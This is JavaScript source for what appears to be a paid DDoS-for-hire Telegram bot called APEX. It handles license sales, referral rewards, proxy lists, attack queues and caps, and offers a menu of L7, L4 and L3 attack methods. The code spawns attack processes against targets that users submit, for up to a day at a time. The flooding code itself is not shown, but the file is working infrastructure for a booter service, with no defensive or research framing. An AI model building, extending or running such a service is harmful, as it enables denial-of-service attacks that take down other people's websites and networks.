const loadJSON = (f, d) => { try { return JSON.parse(fs.readFileSync(f, 'utf8')); } catch { return d; } };
const saveJSON = (f, d) => { try { fs.writeFileSync(f, JSON.stringify(d, null, 2)); } catch (e) { console.error(e); } };

let users     = loadJSON(FILES.users, {});
let licenses  = loadJSON(FILES.licenses, {});
let admins    = loadJSON(FILES.admins, []);
let stats     = loadJSON(FILES.stats, { totalAttacks: 0, totalUsers: 0, totalLicenses: 0 });
let referrals = loadJSON(FILES.referrals, {});
let blacklist = loadJSON(FILES.blacklist, []);

if (!fs.existsSync(FILES.proxies)) fs.writeFileSync(FILES.proxies, '');

function licMaxAttackDuration(lic) {
    const v = lic?.maxAttackDuration;
    return Number.isFinite(v) && v > 0 ? Math.min(v, CONFIG.MAX_ATTACK_DURATION) : CONFIG.DEFAULT_MAX_ATTACK_DURATION;
}
function licMaxThreads(lic) {
    const v = lic?.maxThreads;
    return Number.isFinite(v) && v > 0 ? Math.min(v, CONFIG.HARD_MAX_THREADS) : CONFIG.DEFAULT_MAX_THREADS;
}
function licMaxRate(lic) {
    const v = lic?.maxRate;
    return Number.isFinite(v) && v > 0 ? Math.min(v, CONFIG.HARD_MAX_RATE) : CONFIG.DEFAULT_MAX_RATE;
}

function isBlacklisted(target) {
    let host;
    try {
        const normalized = /^https?:\/\//i.test(target) ? target : 'http://' + target;
        host = new URL(normalized).hostname.toLowerCase();
        if (!host) return null;
    } catch { return null; }

    for (const raw of blacklist) {
        const pat = String(raw).toLowerCase().trim();
        if (!pat) continue;
        if (pat.startsWith('*.')) {
            if (host === pat.slice(2) || host.endsWith(pat.slice(1))) return raw;
        } else if (pat.startsWith('.')) {
            if (host === pat.slice(1) || host.endsWith(pat)) return raw;
        } else if (host === pat || host.endsWith('.' + pat)) return raw;
    }
    return null;
}

const userState       = new Map();
const activeAttacks   = new Map();
const attackQueue     = [];
let   attackCounter   = 0;
let   queueLockedUntil = 0;
let   queueDrainTimer  = null;

let BOT_USERNAME = '';
let botUsernamePromise = null;
function getBotUsername() {
    if (BOT_USERNAME) return Promise.resolve(BOT_USERNAME);
    if (!botUsernamePromise) {
        botUsernamePromise = bot.getMe().then(me => { BOT_USERNAME = me.username; return BOT_USERNAME; }).catch(() => '');
    }
    return botUsernamePromise;
}

const now = () => Date.now();
const DAY = 86400000;
const isOwner = id => Number(id) === CONFIG.OWNER_ID;
const isAdmin = id => isOwner(id) || admins.includes(Number(id));
const esc = s => String(s).replace(/[_*`\[\]()~>#+\-=|{}.!]/g, m => '\\' + m);

function getUser(id) {
    const k = String(id);
    if (!users[k]) {
        users[k] = {
            id: Number(id), username: '', firstName: '',
            joinedAt: now(), licenseKey: null, activatedAt: null, expiresAt: null,
            banned: false, totalAttacks: 0,
            daily: { date: '', count: 0 }, lastAttackAt: 0,
        };
    }
    const u = users[k];
    if (!u.daily) u.daily = { date: '', count: 0 };
    if (typeof u.lastAttackAt !== 'number') u.lastAttackAt = 0;
    return u;
}
function getReferral(id) {
    const k = String(id);
    if (!referrals[k]) referrals[k] = { invitedBy: null, count: 0, rewardedAt: null, rewardKey: null };
    return referrals[k];
}
function todayStr() {
    const d = new Date();
    return `${d.getUTCFullYear()}-${String(d.getUTCMonth()+1).padStart(2,'0')}-${String(d.getUTCDate()).padStart(2,'0')}`;
}
function resetDailyIfNeeded(u) {
    const t = todayStr();
    if (u.daily.date !== t) { u.daily.date = t; u.daily.count = 0; }
}
function getLicenseForUser(userId) {
    const u = users[String(userId)];
    if (!u || !u.licenseKey) return null;
    return licenses[u.licenseKey] || null;
}
function isLicensed(id) {
    const u = users[String(id)];
    if (!u || u.banned) return false;
    return u.expiresAt && u.expiresAt > now();
}
function fmtDate(ts) {
    if (!ts) return '—';
    return new Date(ts).toISOString().replace('T', ' ').slice(0, 16) + ' UTC';
}
function genLicenseKey() {
    const seg = () => Math.random().toString(36).substring(2, 6).toUpperCase().padEnd(4, 'X');
    return `APEX-${seg()}-${seg()}-${seg()}-${seg()}`;
}
function freeMemMB() { return Math.round(os.freemem() / 1048576); }

const PROXY_RE = /^[A-Za-z0-9_.\-]+:\d{1,5}$/;
function parseProxyLines(raw) {
    return String(raw).split(/\r?\n/).map(l => l.trim())
        .filter(l => l.length > 0 && !l.startsWith('#'))
        .map(l => l.replace(/^(?:https?|socks[45]?):\/\//i, ''))
        .filter(l => PROXY_RE.test(l));
}
function mergeProxies(newLines, mode) {
    let existing = [];
    try { existing = fs.readFileSync(FILES.proxies, 'utf8').split('\n').map(l => l.trim()).filter(Boolean); } catch {}
    const finalList = mode === 'replace' ? [...new Set(newLines)] : [...new Set([...existing, ...newLines])];
    fs.writeFileSync(FILES.proxies, finalList.join('\n'));
    return { submitted: newLines.length, added: Math.max(0, finalList.length - existing.length), total: finalList.length, mode };
}

// ─── FORCE-JOIN ───
async function checkMembership(userId) {
    const missing = [];
    for (const ch of FORCE_JOIN) {
        try {
            const m = await bot.getChatMember('@' + ch.username, userId);
            const ok = ['member', 'administrator', 'creator'].includes(m.status);
            if (!ok) missing.push(ch);
        } catch (e) {
            console.warn(`[force-join] Cannot verify @${ch.username}: ${e.message}`);
        }
    }
    return { ok: missing.length === 0, missing };
}
function buildJoinKeyboard(missing) {
    const kb = { inline_keyboard: [] };
    for (const ch of missing) {
        kb.inline_keyboard.push([{ text: `📢 ${ch.title || ch.username}`, url: ch.inviteLink }]);
    }
    kb.inline_keyboard.push([{ text: '✅ I Joined — Verify', callback_data: 'fj_verify' }]);
    return kb;
}
async function sendJoinPrompt(chatId, missing) {
    await bot.sendMessage(chatId,
        `🔒 *Join Required*\n\nTo use *${esc(CONFIG.BOT_NAME)}*, you must join:\n\n` +
        missing.map(c => `• [${esc(c.title || c.username)}](${c.inviteLink})`).join('\n') +
        `\n\nAfter joining, tap *I Joined — Verify*.`,
        { parse_mode: 'Markdown', reply_markup: buildJoinKeyboard(missing), disable_web_page_preview: true }
    ).catch(() => {});
}

// ─── REFERRAL ───
function grantReferralReward(userId) {
    const ref = getReferral(userId);
    if (ref.rewardedAt) return null;
    const key = genLicenseKey();
    licenses[key] = {
        key,
        durationDays: REFERRAL_REWARD.durationDays, maxUses: REFERRAL_REWARD.maxUses,
        dailyLimit: REFERRAL_REWARD.dailyLimit, cooldownSeconds: REFERRAL_REWARD.cooldownSeconds,
        maxConcurrent: REFERRAL_REWARD.maxConcurrent, maxAttackDuration: REFERRAL_REWARD.maxAttackDuration,
        maxThreads: REFERRAL_REWARD.maxThreads, maxRate: REFERRAL_REWARD.maxRate,
        usedCount: 1, usedBy: [{ userId, at: now() }],
        createdAt: now(), expiresAt: now() + 365 * DAY,
        createdBy: 'referral-system', isReferralReward: true,
    };
    saveJSON(FILES.licenses, licenses);
    stats.totalLicenses = (stats.totalLicenses || 0) + 1;
    saveJSON(FILES.stats, stats);

    const u = getUser(userId);
    const startFrom = Math.max(now(), u.expiresAt || 0);
    u.licenseKey = key; u.activatedAt = now();
    u.expiresAt = startFrom + REFERRAL_REWARD.durationDays * DAY;
    u.daily = { date: todayStr(), count: 0 }; u.lastAttackAt = 0;
    saveJSON(FILES.users, users);
    ref.rewardedAt = now(); ref.rewardKey = key;
    saveJSON(FILES.referrals, referrals);
    return key;
}

// ─── PERMISSION ───
function checkUserPermission(userId) {
    const u = getUser(userId);
    const lic = getLicenseForUser(userId);
    if (!u.expiresAt || u.expiresAt <= now())
        return { ok: false, reason: 'Your license has expired. Contact ' + CONFIG.DEV_TAG };

    resetDailyIfNeeded(u);
    const dailyLimit = lic?.dailyLimit ?? 5;
    if (u.daily.count >= dailyLimit)
        return { ok: false, reason: `Daily attack limit reached (${u.daily.count}/${dailyLimit}).` };

    const cooldownMs = (lic?.cooldownSeconds ?? 60) * 1000;
    const remain = u.lastAttackAt + cooldownMs - now();
    if (remain > 0)
        return { ok: false, reason: `Cooldown: wait ${Math.ceil(remain/1000)}s.` };

    const concurrent = [...activeAttacks.values()].filter(a => a.userId === userId).length;
    const maxConc = lic?.maxConcurrent ?? 1;
    if (concurrent >= maxConc)
        return { ok: false, reason: `Concurrent limit reached (${concurrent}/${maxConc}).` };

    return { ok: true, license: lic, user: u };
}
function canAcquireSlot() {
    if (activeAttacks.size >= CONFIG.MAX_CONCURRENT_ATTACKS) return false;
    if (freeMemMB() < CONFIG.MIN_FREE_MEM_MB) return false;
    return true;
}

// ─── QUEUE ───
function enqueueAttack(entry) {
    if (attackQueue.length >= CONFIG.MAX_QUEUE_SIZE) return { ok: false, reason: 'Queue full.' };
    entry.queuedAt = now();
    entry.queueId  = attackQueue.length + 1;
    attackQueue.push(entry);
    return { ok: true, position: attackQueue.length };
}
function removeFromQueueByUser(userId) {
    for (let i = attackQueue.length - 1; i >= 0; i--) {
        if (attackQueue[i].userId === userId) attackQueue.splice(i, 1);
    }
}
function lockQueueFor(ms) { queueLockedUntil = Math.max(queueLockedUntil, now() + ms); }
function scheduleDrain(delayMs) {
    if (queueDrainTimer) return;
    queueDrainTimer = setTimeout(() => { queueDrainTimer = null; drainQueue(); }, delayMs);
}
function drainQueue() {
    if (attackQueue.length === 0) return;
    const lockRemain = queueLockedUntil - now();
    if (lockRemain > 0) { scheduleDrain(lockRemain + 50); return; }
    if (!canAcquireSlot()) { scheduleDrain(2000); return; }

    const head = attackQueue[0];
    const perm = checkUserPermission(head.userId);
    if (!perm.ok) {
        attackQueue.shift();
        try { head.reply(`❌ Queued attack dropped: ${perm.reason}`); } catch {}
        scheduleDrain(50);
        return;
    }
    attackQueue.shift();
    spawnAttackNow(head, true);
}
function onAttackFinished() {
    lockQueueFor(CONFIG.QUEUE_GAP_MS);
    if (attackQueue.length > 0) scheduleDrain(CONFIG.QUEUE_GAP_MS + 100);
}

// ─── SPAWN ───
function normalizeTarget(methodKey, target, port) {
    const M = METHODS[methodKey];
    if (M.layer === 'L7') {
        let t = target;
        if (!/^https?:\/\//i.test(t)) {
            t = (port === 443 ? 'https://' : 'http://') + t;
        }
        try {
            const u = new URL(t);
            const p = parseInt(u.port) || (u.protocol === 'https:' ? 443 : 80);
            return { url: t, port: p };
        } catch {
            return { url: t, port: port || 80 };
        }
    }
    return { url: target, port: port || 0 };
}

function spawnAttackNow(entry, fromQueue = false) {
    const { chatId, userId, methodKey, target, port, duration, threads, reply } = entry;
    const M = METHODS[methodKey];
    if (!M) { try { reply('❌ Unknown method.'); } catch {} return null; }

    const { url: urlStr, port: p } = normalizeTarget(methodKey, target, port);

    const args = [
        '--attack', methodKey, urlStr, String(p || 0),
        String(duration), String(threads), FILES.proxies,
    ];
    const proc = spawn('node', [__filename, ...args], {
        cwd: __dirname,
        stdio: ['ignore', 'pipe', 'pipe'],
        env: { ...process.env, FORCE_COLOR: '0' },
    });

    const attackId = ++attackCounter;
    const endTime  = now() + duration * 1000;

    let stderrBuf = '', stdoutBuf = '';
    proc.stderr.on('data', d => { stderrBuf += d.toString(); if (stderrBuf.length > 16000) stderrBuf = stderrBuf.slice(-16000); });
    proc.stdout.on('data', d => { stdoutBuf += d.toString(); if (stdoutBuf.length > 16000) stdoutBuf = stdoutBuf.slice(-16000); });

    const killTimer = setTimeout(() => {
        if (activeAttacks.has(attackId)) { try { proc.kill('SIGKILL'); } catch {} }
    }, (duration + 15) * 1000);

    activeAttacks.set(attackId, {
        id: attackId, chatId, userId, methodKey, target: urlStr, port: p,
        duration, threads, proc, endTime, startedAt: now(), killTimer, fromQueue,
    });

    const u = getUser(userId);
    resetDailyIfNeeded(u);
    u.daily.count += 1;
    u.lastAttackAt = now();
    u.totalAttacks = (u.totalAttacks || 0) + 1;
    saveJSON(FILES.users, users);
    stats.totalAttacks = (stats.totalAttacks || 0) + 1;
    saveJSON(FILES.stats, stats);

    proc.on('exit', code => {
        clearTimeout(killTimer);
        activeAttacks.delete(attackId);

        let errorTail = '';
        if (code !== 0) {
            const src = (stderrBuf.trim() || stdoutBuf.trim());
            if (src) errorTail = `\n\n📋 Last error:\n\`\`\`\n${src.split('\n').slice(-10).join('\n')}\n\`\`\``;
        }
        const nextIn = attackQueue.length > 0 ? `\n⏭ Next queued attack starts in ${CONFIG.QUEUE_GAP_MS/1000}s` : '';
        bot.sendMessage(chatId,
            `✅ *Attack #${attackId} finished*\n🎯 \`${urlStr}\`\n` +
            `🔧 ${M.layer} · ${M.label}\n⏱ ${duration}s — exit ${code}${nextIn}${errorTail}`,
            { parse_mode: 'Markdown' }
        ).catch(() => {});
        onAttackFinished();
    });

    proc.on('error', err => {
        bot.sendMessage(chatId, `❌ Launch error: ${esc(err.message)}`).catch(() => {});
        onAttackFinished();
    });

    const lic = getLicenseForUser(userId);
    reply(
        `🚀 *Attack #${attackId} started*${fromQueue ? ' (📤 from queue)' : ''}\n\n` +
        `🔧 *${M.layer}* · ${M.label}\n` +
        `🎯 \`${urlStr}\`${p ? ` : ${p}` : ''}\n` +
        `⏱ ${duration}s / ${licMaxAttackDuration(lic)}s cap\n` +
        `🧵 ${threads}t / ${licMaxThreads(lic)}t cap\n\n` +
        `📊 Daily: ${u.daily.count}/${lic?.dailyLimit ?? 5}\n` +
        `🏊 Active: ${activeAttacks.size}/${CONFIG.MAX_CONCURRENT_ATTACKS} | Queue: ${attackQueue.length}`
    );
    return attackId;
}

function dispatchAttack(chatId, userId, methodKey, target, port, duration, threads, reply) {
    const perm = checkUserPermission(userId);
    if (!perm.ok) return reply(`❌ ${perm.reason}`);

    const blocked = isBlacklisted(target);
    if (blocked) return reply(`⛔ *Target blocked* — matches blacklist: \`${esc(blocked)}\``);

    const lic = perm.license;
    duration = Math.min(duration, licMaxAttackDuration(lic));
    threads  = Math.min(threads,  licMaxThreads(lic));

    const entry = { chatId, userId, methodKey, target, port, duration, threads, reply };

    const queueLockRemain = queueLockedUntil - now();
    const activeCount = activeAttacks.size;
    const needsQueue = (activeCount >= CONFIG.MAX_CONCURRENT_ATTACKS) || (queueLockRemain > 0) || (attackQueue.length > 0);

    if (needsQueue) {
        const q = enqueueAttack(entry);
        if (!q.ok) return reply(`❌ ${q.reason}`);

        let etaSec = Math.max(0, Math.ceil(queueLockRemain / 1000));
        if (activeCount > 0) {
            const active = [...activeAttacks.values()][0];
            const activeRemain = Math.max(0, Math.ceil((active.endTime - now()) / 1000));
            etaSec = activeRemain + Math.ceil(CONFIG.QUEUE_GAP_MS / 1000);
        }
        const posAhead = q.position - 1;
        etaSec += posAhead * (duration + Math.ceil(CONFIG.QUEUE_GAP_MS / 1000));

        return reply(
            `⏳ *Queued — Position #${q.position}*\n\n` +
            `🔧 ${METHODS[methodKey].layer} · ${METHODS[methodKey].label}\n` +
            `🎯 \`${target}\`${port ? ` : ${port}` : ''}\n` +
            `⏱ ${duration}s | 🧵 ${threads}t\n\n` +
            `📋 Queue info:\n• Attacks ahead: ${posAhead}\n• Gap: ${CONFIG.QUEUE_GAP_MS/1000}s\n• ETA: ~${etaSec}s\n\n` +
            `_/cancelqueue to cancel_`
        );
    }
    return spawnAttackNow(entry, false);
}

// ─── KEYBOARDS ───
function mainMenuKeyboard(userId) {
    const rows = [
        [{ text: '🚀 New Attack',         callback_data: 'menu_attack'  }],
        [{ text: '📊 My Active Attacks',  callback_data: 'menu_active'  }],
        [{ text: '📋 Queue Status',       callback_data: 'menu_queue'   }],
        [{ text: '🔑 License Info',       callback_data: 'menu_license' }],
        [{ text: '🎁 Invite Friends',     callback_data: 'ref_menu'     }],
        [{ text: '📢 Channel',            url: 'https://t.me/L7APEXNETWORK' }],
        [{ text: '👨‍💻 Developer',          url: CONFIG.DEV_URL }],
    ];
    if (isAdmin(userId)) rows.push([{ text: '🛡 Admin Panel', callback_data: 'menu_admin' }]);
    return { inline_keyboard: rows };
}

function adminMenuKeyboard() {
    return {
        inline_keyboard: [
            [{ text: '📊 Stats',            callback_data: 'adm_stats' },
             { text: '👥 Users',            callback_data: 'adm_users' }],
            [{ text: '🔑 Create License',   callback_data: 'adm_gen_license' },
             { text: '✏️ Edit License',     callback_data: 'adm_edit_license' }],
            [{ text: '📋 Licenses',         callback_data: 'adm_licenses' }],
            [{ text: '⛔ Blacklist',        callback_data: 'bl_menu' }],
            [{ text: '🚫 Ban User',         callback_data: 'adm_ban' },
             { text: '✅ Unban User',       callback_data: 'adm_unban' }],
            [{ text: '♻️ Reset Cooldown',   callback_data: 'adm_reset_cd' }],
            [{ text: '👤 Add Admin',        callback_data: 'adm_add_admin' },
             { text: '🗑 Remove Admin',     callback_data: 'adm_rm_admin' }],
            [{ text: '➕ Add Proxies',      callback_data: 'adm_proxies_add' },
             { text: '♻️ Replace Proxies',  callback_data: 'adm_proxies_replace' }],
            [{ text: '📈 Proxy Count',      callback_data: 'adm_proxies_count' }],
            [{ text: '🏊 Pool Status',      callback_data: 'adm_pool' }],
            [{ text: '📋 Full Queue',       callback_data: 'adm_queue' }],
            [{ text: '🛑 Stop All Attacks', callback_data: 'adm_stop_all' }],
            [{ text: '🗑 Clear Queue',      callback_data: 'adm_clear_queue' }],
            [{ text: '📢 Broadcast',        callback_data: 'adm_broadcast' }],
        ],
    };
}

function layerKeyboard() {
    return {
        inline_keyboard: [
            [{ text: '🌐 L7 (HTTP/HTTPS)', callback_data: 'layer_L7' }],
            [{ text: '⚡ L4 (TCP/UDP)',    callback_data: 'layer_L4' }],
            [{ text: '🔥 L3 (IP/RAW)',      callback_data: 'layer_L3' }],
            [{ text: '❌ Cancel',           callback_data: 'atk_cancel' }],
        ],
    };
}

function methodKeyboard(layer, page = 0) {
    const keys = METHODS_BY_LAYER[layer] || [];
    const perPage = 6;
    const totalPages = Math.max(1, Math.ceil(keys.length / perPage));
    const start = page * perPage;
    const slice = keys.slice(start, start + perPage);

    const rows = [];
    for (let i = 0; i < slice.length; i += 2) {
        const row = [];
        if (slice[i])     row.push({ text: METHODS[slice[i]].label,     callback_data: `meth_${slice[i]}` });
        if (slice[i + 1]) row.push({ text: METHODS[slice[i + 1]].label, callback_data: `meth_${slice[i + 1]}` });
        if (row.length) rows.push(row);
    }

    const navRow = [];
    if (page > 0) navRow.push({ text: '◀️ Prev', callback_data: `methpage_${layer}_${page - 1}` });
    navRow.push({ text: `${page + 1}/${totalPages}`, callback_data: 'noop' });
    if (page < totalPages - 1) navRow.push({ text: 'Next ▶️', callback_data: `methpage_${layer}_${page + 1}` });
    if (navRow.length) rows.push(navRow);

    rows.push([{ text: '↩️ Back to Layer', callback_data: 'back_layer' }]);
    rows.push([{ text: '❌ Cancel', callback_data: 'atk_cancel' }]);
    return { inline_keyboard: rows };
}

function attackConfirmKeyboard() {
    return {
        inline_keyboard: [
            [{ text: '✅ Confirm & Start', callback_data: 'atk_confirm' },
             { text: '❌ Cancel',           callback_data: 'atk_cancel' }],
        ],
    };
}

function editLicenseKeyboard(key) {
    return {
        inline_keyboard: [
            [{ text: '📅 Edit Duration Days',    callback_data: `edit_days_${key}` }],
            [{ text: '👥 Edit Activations',      callback_data: `edit_uses_${key}` }],
            [{ text: '📊 Edit Daily Limit',      callback_data: `edit_daily_${key}` }],
            [{ text: '⏳ Edit Cooldown',         callback_data: `edit_cooldown_${key}` }],
            [{ text: '🧵 Edit Max Concurrent',   callback_data: `edit_concurrent_${key}` }],
            [{ text: '⏱ Edit Max Attack Dur.',  callback_data: `edit_atkdur_${key}` }],
            [{ text: '⚡ Edit Max Threads',      callback_data: `edit_threads_${key}` }],
            [{ text: '🚀 Edit Max Rate',         callback_data: `edit_rate_${key}` }],
            [{ text: '🗑 Delete License',        callback_data: `edit_delete_${key}` }],
        ],
    };
}

function tierKeyboard(step) {
    if (step === 'atkdur') return { inline_keyboard: [
        [{ text: '60s',   callback_data: 'tier_atk_60' }, { text: '120s',  callback_data: 'tier_atk_120' }, { text: '600s',  callback_data: 'tier_atk_600' }],
        [{ text: '3600s', callback_data: 'tier_atk_3600' }, { text: '86400s', callback_data: 'tier_atk_86400' }],
    ]};
    if (step === 'threads') return { inline_keyboard: [
        [{ text: '10',  callback_data: 'tier_thr_10' }, { text: '20',  callback_data: 'tier_thr_20' }, { text: '50',  callback_data: 'tier_thr_50' }, { text: '100', callback_data: 'tier_thr_100' }],
    ]};
    if (step === 'rate') return { inline_keyboard: [
        [{ text: '32',  callback_data: 'tier_rate_32' }, { text: '64',  callback_data: 'tier_rate_64' }, { text: '100', callback_data: 'tier_rate_100' }, { text: '200', callback_data: 'tier_rate_200' }],
    ]};
    return null;
}

// ─── BOT INIT ───
const bot = new Bot(CONFIG.BOT_TOKEN, { polling: true });

bot.setMyCommands([
    { command: 'start',       description: 'Start / Main menu' },
    { command: 'attack',      description: 'Quick attack: /attack <target> <method> [dur] [threads]' },
    { command: 'methods',     description: 'List all attack methods' },
    { command: 'active',      description: 'My active attacks' },
    { command: 'queue',       description: 'View current attack queue' },
    { command: 'quota',       description: 'Check cooldown + daily quota + caps' },
    { command: 'invite',      description: 'Get your invite link' },
    { command: 'channel',     description: 'Join official channel' },
    { command: 'dev',         description: 'Contact developer' },
    { command: 'cancel',      description: 'Cancel current operation' },
    { command: 'cancelqueue', description: 'Cancel my queued attacks' },
    { command: 'admin',       description: 'Admin panel' },
]).catch(() => {});

getBotUsername().catch(() => {});

// ─── /start ───
bot.onText(/^\/start(?:@\w+)?(?:\s+(.+))?$/, async (msg, match) => {
    const chatId = msg.chat.id, userId = msg.from.id;
    const payload = (match[1] || '').trim();

    const u = getUser(userId);
    u.username  = msg.from.username || u.username;
    u.firstName = msg.from.first_name || u.firstName;
    saveJSON(FILES.users, users);

    if (u.banned) return bot.sendMessage(chatId, '⛔️ You are banned.');

    const isNewRef = !referrals[String(userId)];
    const ref = getReferral(userId);

    const refMatch = payload.match(/^ref_(\d+)$/);
    if (refMatch && isNewRef) {
        const inviterId = Number(refMatch[1]);
        if (inviterId !== userId) {
            ref.invitedBy = inviterId;
            saveJSON(FILES.referrals, referrals);
            const inviterRef = getReferral(inviterId);
            inviterRef.count = (inviterRef.count || 0) + 1;
            saveJSON(FILES.referrals, referrals);

            bot.sendMessage(inviterId,
                `🎉 *New invite!*\nProgress: *${inviterRef.count}/${CONFIG.REFERRAL_TARGET}*`,
                { parse_mode: 'Markdown' }).catch(() => {});

            if (inviterRef.count >= CONFIG.REFERRAL_TARGET && !inviterRef.rewardedAt) {
                const key = grantReferralReward(inviterId);
                if (key) bot.sendMessage(inviterId,
                    `🎁 *Referral Reward!*\n\n🔑 \`${key}\`\n\n` +
                    `📅 ${REFERRAL_REWARD.durationDays}d | 📊 ${REFERRAL_REWARD.dailyLimit}/day | ⏳ ${REFERRAL_REWARD.cooldownSeconds}s\n` +
                    `⚡ ${REFERRAL_REWARD.maxThreads}t | 🧵 ${REFERRAL_REWARD.maxConcurrent}\n\n✅ Active on your account.`,
                    { parse_mode: 'Markdown' }).catch(() => {});
            }
        }
    }

    const join = await checkMembership(userId);
    if (!join.ok) return sendJoinPrompt(chatId, join.missing);
    return showMainPanel(chatId, userId, msg.from.first_name);
});

async function showMainPanel(chatId, userId, firstName) {
    const u = getUser(userId);
    if (u.banned) return bot.sendMessage(chatId, '⛔️ You are banned.');

    if (!isLicensed(userId)) {
        userState.set(chatId, { step: 'await_license', data: {} });
        return bot.sendMessage(chatId,
            `⚡ *${esc(CONFIG.BOT_NAME)}*\n\nWelcome ${esc(firstName || 'friend')} 👋\n\n` +
            `🔑 Send your license key.\n📝 \`APEX-XXXX-XXXX-XXXX-XXXX\`\n\n` +
            `💡 No key? Invite friends via *🎁 Invite Friends*.\n` +
            `📢 Channel: [@L7APEXNETWORK](https://t.me/L7APEXNETWORK)\n` +
            `👨‍💻 Dev: ${esc(CONFIG.DEV_TAG)}`,
            { parse_mode: 'Markdown', reply_markup: { inline_keyboard: [
                [{ text: '🎁 Invite Friends', callback_data: 'ref_menu' }],
                [{ text: '📢 Channel',         url: 'https://t.me/L7APEXNETWORK' }],
                [{ text: '👨‍💻 Developer',       url: CONFIG.DEV_URL }],
            ] } });
    }

    const lic = getLicenseForUser(userId);
    resetDailyIfNeeded(u);
    saveJSON(FILES.users, users);

    const daysLeft = Math.max(0, Math.ceil((u.expiresAt - now()) / DAY));
    const cdRemain = Math.max(0, Math.ceil((u.lastAttackAt + (lic?.cooldownSeconds ?? 60)*1000 - now()) / 1000));
    const activeInfo = activeAttacks.size > 0 ? `🔴 Active: #${[...activeAttacks.values()][0].id}` : '🟢 Idle';
    const queueLock = Math.max(0, Math.ceil((queueLockedUntil - now()) / 1000));

    return bot.sendMessage(chatId,
        `⚡ *${esc(CONFIG.BOT_NAME)}*\n\n` +
        `👤 ID: \`${userId}\`\n📅 Valid: ${daysLeft}d\n📊 Daily: ${u.daily.count}/${lic?.dailyLimit ?? 5}\n` +
        `⏳ CD: ${cdRemain > 0 ? cdRemain + 's' : 'ready'}\n` +
        `⏱ Caps: ${licMaxAttackDuration(lic)}s | ${licMaxThreads(lic)}t\n\n` +
        `🏊 *Pool:*\n• ${activeInfo}\n• Queue: ${attackQueue.length}/${CONFIG.MAX_QUEUE_SIZE}\n• Gap: ${CONFIG.QUEUE_GAP_MS/1000}s` +
        (queueLock > 0 ? `\n• 🔒 Next in: ${queueLock}s` : '') +
        `\n\n📢 [@L7APEXNETWORK](https://t.me/L7APEXNETWORK) · 👨‍💻 ${esc(CONFIG.DEV_TAG)}\n\nChoose:`,
        { parse_mode: 'Markdown', reply_markup: mainMenuKeyboard(userId), disable_web_page_preview: true }
    );
}

// ─── COMMANDS ───
bot.onText(/^\/invite/, async (msg) => {
    const chatId = msg.chat.id, userId = msg.from.id;
    const uname = await getBotUsername();
    if (!uname) return bot.sendMessage(chatId, '⚠️ Try again in a moment.');
    const ref = getReferral(userId);
    const link = `https://t.me/${uname}?start=ref_${userId}`;
    const count = ref.count || 0;
    const filled = Math.min(count, CONFIG.REFERRAL_TARGET);
    const bar = '█'.repeat(filled) + '░'.repeat(Math.max(0, CONFIG.REFERRAL_TARGET - filled));
    bot.sendMessage(chatId,
        `🎁 *Invite & Earn*\n\n\`${link}\`\n\nProgress: ${bar} *${count}/${CONFIG.REFERRAL_TARGET}*\n\n` +
        `🎁 ${CONFIG.REFERRAL_TARGET} invites = FREE license`,
        { parse_mode: 'Markdown' });
});

bot.onText(/^\/channel/, (msg) => {
    bot.sendMessage(msg.chat.id, `📢 *Official Channel*\n\n[Join @L7APEXNETWORK](https://t.me/L7APEXNETWORK)`,
        { parse_mode: 'Markdown', disable_web_page_preview: true });
});

bot.onText(/^\/dev/, (msg) => {
    bot.sendMessage(msg.chat.id, `👨‍💻 *Developer*\n\n[Contact ${esc(CONFIG.DEV_TAG)}](${CONFIG.DEV_URL})`,
        { parse_mode: 'Markdown', disable_web_page_preview: true });
});

bot.onText(/^\/methods/, (msg) => {
    const build = (layer) => {
        const keys = METHODS_BY_LAYER[layer];
        return `\n*${layer}* (${keys.length})\n` + keys.map(k => `• \`${k}\` — ${METHODS[k].label}`).join('\n');
    };
    bot.sendMessage(msg.chat.id,
        `🎯 *Available Attack Methods*\n` + build('L7') + build('L4') + build('L3') +
        `\n\n_Use /attack to start._`,
        { parse_mode: 'Markdown' });
});

bot.onText(/^\/queue/, (msg) => {
    const chatId = msg.chat.id, userId = msg.from.id;
    const queueLock = Math.max(0, Math.ceil((queueLockedUntil - now()) / 1000));
    let txt = '📋 *Attack Queue*\n\n';
    if (activeAttacks.size > 0) {
        const a = [...activeAttacks.values()][0];
        const rem = Math.max(0, Math.ceil((a.endTime - now()) / 1000));
        const M = METHODS[a.methodKey];
        txt += `🔴 *Active:* #${a.id} → \`${a.target}\` (${rem}s)\n${M.layer} · ${M.label}\n\n`;
    } else {
        txt += `🟢 *Active:* none\n\n`;
    }
    if (queueLock > 0) txt += `🔒 *Queue cooldown:* ${queueLock}s\n\n`;
    if (!attackQueue.length) {
        txt += `📭 Queue empty`;
    } else {
        txt += `⏳ *Queued:* ${attackQueue.length}/${CONFIG.MAX_QUEUE_SIZE}\n\n`;
        attackQueue.slice(0, 15).forEach((q, i) => {
            const mine = q.userId === userId ? ' ⬅️' : '';
            const M = METHODS[q.methodKey];
            txt += `${i + 1}. \`${q.target}\` — ${q.duration}s ${M.layer}·${M.label}${mine}\n`;
        });
        if (attackQueue.length > 15) txt += `... +${attackQueue.length - 15} more\n`;
    }
    bot.sendMessage(chatId, txt, { parse_mode: 'Markdown' });
});

bot.onText(/^\/quota/, (msg) => {
    const chatId = msg.chat.id, userId = msg.from.id;
    if (!isLicensed(userId)) return bot.sendMessage(chatId, '❌ No active license.');
    const u = getUser(userId), lic = getLicenseForUser(userId);
    resetDailyIfNeeded(u);
    saveJSON(FILES.users, users);
    const cdRemain = Math.max(0, Math.ceil((u.lastAttackAt + (lic?.cooldownSeconds ?? 60)*1000 - now()) / 1000));
    const dailyLeft = (lic?.dailyLimit ?? 5) - u.daily.count;
    const queueLock = Math.max(0, Math.ceil((queueLockedUntil - now()) / 1000));
    bot.sendMessage(chatId,
        `📊 *Your Quota*\n\n` +
        `• Daily: ${u.daily.count}/${lic?.dailyLimit ?? 5} (${dailyLeft} left)\n` +
        `• Cooldown: ${cdRemain > 0 ? cdRemain+'s' : '✅ ready'}\n` +
        `• Concurrent: ${lic?.maxConcurrent ?? 1}\n\n` +
        `🎯 *Caps*\n• ${licMaxAttackDuration(lic)}s | ${licMaxThreads(lic)}t\n\n` +
        `🏊 *Pool*\n• Active: ${activeAttacks.size}/${CONFIG.MAX_CONCURRENT_ATTACKS} | ⏳ Queue: ${attackQueue.length}` +
        (queueLock > 0 ? `\n• 🔒 Next in: ${queueLock}s` : ''),
        { parse_mode: 'Markdown' });
});

bot.onText(/^\/admin/, (msg) => {
    if (!isAdmin(msg.from.id)) return;
    bot.sendMessage(msg.chat.id, '🛡 *Admin Panel*', { parse_mode: 'Markdown', reply_markup: adminMenuKeyboard() });
});

